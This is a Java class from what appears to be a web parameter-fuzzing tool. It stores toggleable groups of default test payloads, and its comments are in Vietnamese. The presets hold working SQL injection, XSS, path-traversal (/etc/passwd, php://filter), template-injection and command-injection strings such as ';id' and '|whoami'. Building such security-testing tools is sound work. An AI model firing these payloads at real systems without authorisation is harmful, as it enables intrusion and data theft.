package paramstorm.core;

import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;

/**
 * Quản lý các nhóm payload: bật/tắt từng nhóm, thêm/xoá payload trong nhóm.
 * Mỗi nhóm là LinkedHashSet nên tự loại trùng mà vẫn giữ thứ tự nhập.
 */
public final class PayloadStore {

    private final Map<String, Set<String>> groups = new LinkedHashMap<>();
    private final Map<String, Boolean> enabled = new LinkedHashMap<>();

    /** Preset mặc định; chỉ "Special chars" và "SQLi" được bật sẵn. */
    public static PayloadStore withDefaults() {
        PayloadStore s = new PayloadStore();
        s.addGroup("Special chars", List.of(
                "'", "\"", "`", "<", ">", "{", "}", "[", "]", "(", ")",
                ";", "|", "&", "$", "\\", "%00"));
        s.addGroup("SQLi", List.of(
                "' OR 1=1-- -",
                "\" OR \"1\"=\"1",
                "' OR SLEEP(5)-- -",
                "'/**/OR/**/1=1-- -",
                "'%09OR%091=1-- -",
                "' UNION SELECT NULL-- -",
                "'||(SELECT 1)||'",
                "admin'-- -",
                "') OR ('1'='1"));
        s.addGroup("XSS", List.of(
                "<script>alert(1)</script>",
                "\"><svg onload=alert(1)>",
                "javascript:alert(1)",
                "\"><body onload=alert(1)>"));
        s.addGroup("LFI / Path", List.of(
                "../../../../etc/passwd",
                "..%2f..%2f..%2fetc%2fpasswd",
                "....//....//etc/passwd",
                "php://filter/convert.base64-encode/resource=index.php",
                "/proc/self/environ"));
        s.addGroup("SSTI", List.of(
                "{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "{{config}}"));
        s.addGroup("Cmd Inj", List.of(
                ";id", "|id", "&&id", "$(id)", "`id`", ";sleep 5", "|whoami"));

        s.groups.keySet().forEach(name -> s.enabled.put(name, false));
        s.enabled.put("Special chars", true);
        s.enabled.put("SQLi", true);
        return s;
    }

    public void addGroup(String name, List<String> payloads) {
        groups.put(name, new LinkedHashSet<>(payloads));
        enabled.put(name, true);
    }

    public void setGroupEnabled(String name, boolean on) {
        if (groups.containsKey(name)) {
            enabled.put(name, on);
        }
    }

    public boolean isGroupEnabled(String name) {
        return Boolean.TRUE.equals(enabled.get(name));
    }

    /** Payload của một nhóm, theo thứ tự nhập. Nhóm không tồn tại trả về danh sách rỗng. */
    public List<String> payloadsOf(String name) {
        Set<String> set = groups.get(name);
        return set == null ? List.of() : new ArrayList<>(set);
    }

    /** Thêm payload vào nhóm; trùng thì bỏ qua. */
    public void addPayload(String name, String payload) {
        Set<String> set = groups.get(name);
        if (set != null) {
            set.add(payload);
        }
    }

    public void removePayload(String name, String payload) {
        Set<String> set = groups.get(name);
        if (set != null) {
            set.remove(payload);
        }
    }

    /** Toàn bộ payload của các nhóm đang bật, đã loại trùng, giữ thứ tự. */
    public List<String> activePayloads() {
        Set<String> out = new LinkedHashSet<>();
        for (Map.Entry<String, Set<String>> e : groups.entrySet()) {
            if (isGroupEnabled(e.getKey())) {
                out.addAll(e.getValue());
            }
        }
        return new ArrayList<>(out);
    }

    public List<String> groupNames() {
        return new ArrayList<>(groups.keySet());
    }
}
